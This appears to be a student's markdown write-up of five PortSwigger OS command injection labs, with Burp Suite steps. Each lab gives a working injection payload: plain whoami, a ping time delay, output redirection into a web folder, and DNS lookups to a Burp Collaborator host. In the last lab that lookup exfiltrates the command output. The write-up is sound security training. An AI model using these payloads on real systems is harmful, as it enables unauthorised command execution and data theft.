# LAB - 1  

## OS command injection, simple case

- About

  - This lab contains an OS command injection vulnerability in the product stock checker.
  - The application executes a shell command containing user-supplied product and store IDs and returns the raw output from the command in its response.
  - To solve the lab, execute the `whoami` command to determine the name of the current user.

**(a)** Using Burp Suite to Intercept and Modify a Request (Check Stock)

- Burp Suite Proxy to Repeater

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/0bcd9e75-e51e-4ae0-9278-e1c06e12362b)

- Modify : `1|whoami`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/8333e9a9-01bc-4adb-acc1-582bcab2ae32)

> SOLVED

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/b24972a0-f739-47b7-aba5-6ef3ba139467)


***

# LAB - 2

## Blind OS command injection with time delays

- About

  - This lab contains a blind OS command injection vulnerability in the feedback function.
  - The application executes a shell command containing the user-supplied details. The output from the command is not returned in the response.
  - To solve the lab, exploit the blind OS command injection vulnerability to cause a 10 second delay.

**(a)** Using Burp Suite to Intercept and Modify a Request (Submit Feedback)

- Burp Suite Proxy to Repeater

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/fd209c87-633f-4681-9a96-6263c83e4839)

- Modify : `email=x||ping+-c+10+127.0.0.1||`

> The Response Responds after **10 Seconds** (Delay)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/1343c5ea-9251-435b-ab2e-ccd62360e3ff)

> SOLVED

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/8625f795-87a1-417d-8788-115dd9fc4ae4)


***

# LAB - 3

## Blind OS command injection with output redirection

- About

  - This lab contains a blind OS command injection vulnerability in the feedback function.
  - The application executes a shell command containing the user-supplied details. 
  - The output from the command is not returned in the response. 
  - However, you can use output redirection to capture the output from the command. There is a writable folder at: `/var/www/images/`
  - The application serves the images for the product catalog from this location. 
  - You can redirect the output from the injected command to a file in this folder, and then use the image loading URL to retrieve the contents of the file.
  - To solve the lab, execute the `whoami` command and retrieve the output.

**(a)** Using Burp Suite to Intercept and Modify a Request (Submit Feedback)

- Burp Suite Proxy to Repeater

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/220a6bc8-d534-4668-a0c7-4457b2ddd5a3)

- Modify : `email=||whoami>/var/www/images/output.txt||`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/6d02a75f-71a0-4517-a5a7-b3e0592d6985)

- At Proxy

  - Intercept again for the Main Page

  - Send it to the Repeater

  - Modify the FileName : `filename=output.txt`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/70f536f4-0855-4be1-b14e-03e5201ad6a1)

> SOLVED

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/5a6fcc05-afea-4f6e-ab99-bf95ec94e499)



***

# LAB - 4

## Blind OS command injection with out-of-band interaction

- About

  - This lab contains a blind OS command injection vulnerability in the feedback function.
  - The application executes a shell command containing the user-supplied details. 
  - The command is executed asynchronously and has no effect on the application's response. 
  - It is not possible to redirect output into a location that you can access. 
  - However, you can trigger out-of-band interactions with an external domain.
  - To solve the lab, exploit the blind OS command injection vulnerability to issue a DNS lookup to Burp Collaborator.

**(a)** Using Burp Suite to Intercept and Modify a Request (Submit Feedback)

- Burp Suite Proxy to Repeater

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/05e3f048-1270-4af1-93ad-0fad7957ca83)

- Modify : `email=x||nslookup+x.BURP-COLLABORATOR-SUBDOMAIN||`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/1746a766-fe26-4e1f-9bd7-2c4825507485)

- Right Click and Select `Insert Collaboration Payload`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/48c3d788-59fa-4755-bc1a-3223d7a330d6)

> LAB WILL BE SOLVED

***

# LAB - 5

## Blind OS command injection with out-of-band data exfiltration

- About

  - This lab contains a blind OS command injection vulnerability in the feedback function.
  - The application executes a shell command containing the user-supplied details. 
  - The command is executed asynchronously and has no effect on the application's response. 
  - It is not possible to redirect output into a location that you can access. 
  - However, you can trigger out-of-band interactions with an external domain.
  - To solve the lab, execute the `whoami` command and exfiltrate the output via a DNS query to Burp Collaborator. 
  - You will need to enter the name of the current user to complete the lab.

**(a)** Using Burp Suite to Intercept and Modify a Request (Submit Feedback)

- Burp Suite Proxy to Repeater

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/1762287a-3a4a-4fa5-b25c-6d93c4803a6b)

- Go to the Collaborator tab.

- Click `Copy to clipboard` to copy a unique Burp Collaborator payload to your clipboard.

- Modify the email parameter, changing it to something like the following, but insert your Burp Collaborator subdomain where indicated: `email=||nslookup+`whoami`.BURP-COLLABORATOR-SUBDOMAIN||`

- Go back to the Collaborator tab, and click `Poll now`.

- You should see some DNS interactions that were initiated by the application as the result of your payload. 

- If you don't see any interactions listed, wait a few seconds and try again, since the server-side command is executed asynchronously.

- Observe that the output from your command appears in the subdomain of the interaction, and you can view this within the Collaborator tab. 

- The full domain name that was looked up is shown in the Description tab for the interaction.

- To complete the lab, enter the name of the current user.




















